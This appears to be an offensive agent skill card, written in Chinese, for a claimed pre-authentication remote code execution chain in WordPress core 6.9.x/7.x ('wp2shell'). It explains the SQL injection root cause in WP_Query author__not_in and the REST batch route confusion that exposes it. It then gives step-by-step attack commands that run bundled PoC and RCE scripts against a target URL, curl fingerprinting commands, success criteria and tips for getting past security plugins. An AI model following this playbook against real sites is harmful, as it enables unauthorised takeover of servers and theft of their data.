---
name: wordpress-core-unauth-rce-2026
aliases: ["wp6.9不用登录能打吗", "新版wp没账号能打穿吗", "wp2shell现在还能用吗", "wp版本6.9能直接打通吗"]
description: "Use when 目标跑 WordPress 6.9.x/7.x（wp2shell）。"
version: 1.0.0
tags: [wordpress, wordpress-core, wp2shell, cve-2026-63030, cve-2026-60137, 63030, 60137, rest-api, batch-route-confusion, wp-query, author-not-in, sqli, sql-injection, cwe-89, rce, unauth, preauth, 6-9-0, 6-9-4, default-install, adam-kues, assetnote, ghsa-ff9f-jf42-662q, ghsa-fpp7-x2x2-2mjf]
---

# wp2shell —— WordPress 核心未认证 RCE

```
CVE-2026-63030  REST API batch route confusion
       +
CVE-2026-60137  WP_Query author__not_in SQL 注入
       ↓
默认安装的 WordPress 预认证 RCE

影响：6.9.0 – 6.9.4 和 7.x（补丁前）
发现：Adam Kues (Assetnote / Searchlight Cyber)，2026-07-17 披露
GHSA-ff9f-jf42-662q / GHSA-fpp7-x2x2-2mjf
```

## 根因：一行守卫的数组/字符串差异

```php
// wp-includes/class-wp-query.php ~2403
if ( ! empty( $query_vars['author__not_in'] ) ) {
    if ( is_array( $query_vars['author__not_in'] ) ) {        // ← 守卫只对 ARRAYS 生效
        $query_vars['author__not_in'] = array_unique( array_map( 'absint', $query_vars['author__not_in'] ) );
        sort( ... );
    }
}
```

传**字符串**就不会进 `is_array()` 分支 → 原值直接进 SQL → 注入。

## 为什么需要链（63030 的作用）

`author__not_in` 正常情况下不接受外部输入。CVE-2026-63030 的 **REST API batch route confusion**
让攻击者把一个查询参数绕到 `WP_Query` 的 `author__not_in` 上——两个洞单独都不够，串起来才是预认证 RCE。

## 打

```bash
cd TGSEC-Qtzuu/domains/0day-exploits/gh-2026-batch/SanWRoot__wp2shell-LAB-POC/wp2shell
ls -la
#   wp2shell.py   unified PoC (stdlib only, by 0xsha)
#   poc.py        detection PoC (by sergiointel)
#   rce.py        full RCE (KittySploit Team & 0xsha)
```

```bash
# 1) 只判活（不写不炸）
python3 poc.py --url https://TARGET

# 2) 完整链
python3 rce.py --url https://TARGET --cmd "id"

# 3) 一步到位
python3 wp2shell.py --url https://TARGET --cmd "id"
```

## 判据

```
L1  /wp-json/ 可达 且版本在 6.9.0–6.9.4 / 7.x    → 面在
L2  poc.py 返回注入 oracle（时间差/报错）          → SQLi 成立
L3  rce.py --cmd 回显                            → RCE
```

```bash
# 版本与指纹
curl -s https://TARGET/wp-json/ | head -c 300
curl -s https://TARGET/ | grep -oE 'wp-includes[^\"]*ver=[0-9.]+' | head -3
curl -s https://TARGET/feed/ | grep -oE '<generator>[^<]+'
```

## 坑

- **只在默认安装才成立。** 装了安全插件（Wordfence 等的 SQLi 规则）会拦。
- 必须是 6.9.0–6.9.4 / 7.x 补丁前。6.8.x 及以下没有这条链。
- batch route confusion 依赖 `/wp-json/batch/v1` 开放（默认开）。
- 打之前先跑 `poc.py`，别直接 `rce.py`——注入点不对会白花时间。
- 目标若把 `author__not_in` 用 `absint` 包了一层（插件加固），链断。

## 与已有卡的关系

- `wordpress-pentest` —— 通用 WP 打法（枚举/xmlrpc/插件）
- `wordpress-plugin-1day-pack-2026` —— 40 条插件 CVE
- `wordpress-attack-router` —— 场景分流
- **本卡是核心级未认证 RCE，优先级高于上面所有插件洞**

## 一句话

```
版本对 → curl /wp-json/ 活 → python3 rce.py --cmd "id"
```
